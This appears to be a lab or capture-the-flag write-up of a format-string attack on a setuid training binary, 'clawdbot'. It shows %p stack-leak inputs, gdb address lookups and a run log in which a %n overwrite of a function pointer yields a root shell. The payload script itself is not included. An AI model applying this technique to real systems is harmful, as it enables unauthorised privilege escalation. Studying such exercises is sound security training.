//////////////////////Format String Attack//////////////////////

Report of exploit.py
Further commentary can be found in the script exploit.py

//////////////////////Idea

Taking advantage of variadic function printf being used as printf(message); (without specifying arguement type and size)
we can achieve data exfiltration (read data from the stack we were not supposed to have read) and also write to any data pointrd to from the stack using %n.
The goal is to make this global function pointer void (\*process)() = pretend_to_work; point to function all_your_base_are_belong_to_us so that when the program calls process() it will execute:
execl("/bin/sh", "sh", NULL); which gives us a root shell because earlier the program executed setresuid(0,0,0);

//////////////////////Workflow

1. Exploit Layout and Initial Thoughts
   Created a layout for exploit.py with placeholder values
   


   We do not have much space to overwrite because the reading is bound checked, so we cannot induce a buffer overflow attack.

   Initially ran the program with different argv[1] inputs to get a vague idea on how the problem should be approached.
   ->input a:
   bot@a33502ca4f23:/workdir$ clawdbot a
   Prompt received: a!
   ->input "%s":
   bot@a33502ca4f23:/workdir$ clawdbot "%s"
   Prompt received: Prompt received: %s!
   !
   ->input "%s.%s":
   bot@a33502ca4f23:/workdir$ clawdbot "%s.%s"
   Prompt received: Prompt received: %s!
   .%s.%s!
   on the bottom 2 tests above i did come accross valid pointers that can be printed as strings of characters.

2. Determining the Address of the global variable process
   could read assembly code
   with clawdbot `perl -e 'print "%x."x10'` i can guess which prints look like .text addresses
   gdb --args clawdbot

   (gdb) b main
   Breakpoint 1 at 0x8049cb2
   (gdb) b printf
   Breakpoint 2 at 0x8049050

   (gdb) p &all_your_base_are_belong_to_us
   $1 = (<text variable, no debug info> *) 0x8049c6d <all_your_base_are_belong_to_us>
   (gdb) p &pretend_to_work
   $2 = (<text variable, no debug info> *) 0x804988d <pretend_to_work>
   (gdb) p &process
   $3 = (<data variable, no debug info> *) 0x804e044 <process>

   bot@ab78d7288a14:/workdir$ clawdbot AAAA.%p.%p.%p.%p.%p.%p.%p.%p
   Prompt received: AAAA.0x804bc53.0xffffd7b3.0xf7e2c600.0x41414141.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e!

   From A (0x41414141) appearing in the 4th position above I know that the format string offset is 4.
   Using gbd I managed to get these 2 addresses (pointing to the code segment .text)
   0x08049c6d all_your_base_are_belong_to_us
   0x0804988d pretend_to_work
   their offset is 0x3e0 (all_your_base_belongs_to_us is higher up as an address)

   (gdb) run clawdbot AAAA.%p.%p.%p.%p
   esp 0xffcc5518

   I know the address of the process varible that a global variable on the .data section.

   esp - all_yourbase


   clawdbot '%4$d'
   Offset 4 did not work: Once I replaced AAAA with a raw address, alignment changed and offset is no longer 4.
   (gdb) run `cat /tmp/payload`
   Starting program: /usr/sbin/clawdbot `cat /tmp/payload`
   [Thread debugging using libthread_db enabled]
   Using host libthread_db library "/lib/i386-linux-gnu/libthread_db.so.1".

   Program received signal SIGILL, Illegal instruction.
   0x0804a39b in __evilcc_entry ()
   (gdb) x/wx 0x804e044
   0x804e044 <process>:    0x0804988d
   (gdb) run a
   The program being debugged has been started already.
   Start it from the beginning? (y or n) y
   Starting program: /usr/sbin/clawdbot a
   [Thread debugging using libthread_db enabled]
   Using host libthread_db library "/lib/i386-linux-gnu/libthread_db.so.1".

   Program received signal SIGILL, Illegal instruction.
   0x0804a39b in __evilcc_entry ()
   (gdb) x/wx 0x804e044
   0x804e044 <process>:    0x0804988d


3. i achieved data exfiltration (read data from the stack i was not supposed to have read)

//////////////////////Exploit run:

$ docker run --rm --privileged -v `pwd`/exploit.py:/exploit.py -it ethan42/clawdbot:latest bash
bot@a214b2962a8b:~$ python3 /exploit.py > /tmp/payload
bot@a214b2962a8b:~$ whoami
bot
bot@a214b2962a8b:~$ clawdbot `cat /tmp/payload`
... [snip] ...

# whoami

root
